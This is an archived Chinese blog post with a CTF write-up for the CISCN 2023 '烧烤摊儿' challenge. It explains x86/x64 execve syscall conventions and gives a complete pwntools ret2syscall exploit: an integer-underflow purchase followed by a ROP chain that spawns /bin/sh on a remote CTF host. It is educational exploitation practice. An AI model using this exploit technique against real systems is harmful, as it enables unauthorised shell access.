---
title: PWN入门-ret2syscall做题
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/05/10/PWN%E5%85%A5%E9%97%A8-ret2syscall%E5%81%9A%E9%A2%98
published_at: '2024-05-10'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- PWN
summary: PWN入门-ret2syscall做题[CISCN 2023 初赛]烧烤摊儿x86下syscall的中断方法为int 0x80，x64下为syscall。 在x86下execve的系统调用号为0x0B，保存在eax，传参分别在ebx、ecx、edx。
  在x64下execve的系统调用号为0x3B，保存在rax，传参分别...
license: 版权归原作者所有
content_hash: sha256:d2a3c706f8fbd7f91567e3e70a2590c2e97180a78a43c0690e223467a4589efa
---

> **原文标题**：PWN入门-ret2syscall做题
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/05/10/PWN%E5%85%A5%E9%97%A8-ret2syscall%E5%81%9A%E9%A2%98>
> **发布日期**：2024-05-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## [CISCN 2023 初赛]烧烤摊儿

x86下`syscall`的中断方法为`int 0x80`，x64下为`syscall`。

在x86下`execve`的系统调用号为0x0B，保存在`eax`，传参分别在`ebx`、`ecx`、`edx`。

在x64下`execve`的系统调用号为0x3B，保存在`rax`，传参分别在`rdi`、`rsi`、`rdx`。

这道题是x64。

至于钱不够可以买负数瓶啤酒。

```python
from pwn import *
context(arch='amd64',os='linux',log_level='debug')
p=remote('node4.anna.nssctf.cn',28543)
elf=ELF('./attachment')
rop=ROP(elf)
p.recvuntil('> ')
p.sendline(b'1')
p.sendline(b'1')
p.sendline(b'-999999')
p.recvuntil('> ')
p.sendline(b'4')
p.recvuntil('> ')
p.sendline(b'5')
shellcode=b'/bin/sh\x00'
padding=cyclic(0x20)
pop_rax_ret=p64(rop.find_gadget(['pop rax','ret'])[0])
int_num=p64(0x3B)
pop_rdi_ret=p64(rop.find_gadget(['pop rdi','ret'])[0])
shellcode_addr=p64(elf.symbols['name'])
pop_rsi_ret=p64(rop.find_gadget(['pop rsi','ret'])[0])
value_zero=p64(0)
pop_rdx_pop_rbx_ret=p64(rop.find_gadget(['pop rdx','pop rbx','ret'])[0])
syscall80_addr=p64(rop.find_gadget(['syscall'])[0])
payload1=flat([shellcode,padding,pop_rax_ret,int_num,pop_rdi_ret,shellcode_addr,pop_rsi_ret,value_zero,pop_rdx_pop_rbx_ret,value_zero,value_zero,syscall80_addr])
p.sendline(payload1)
p.interactive()
```
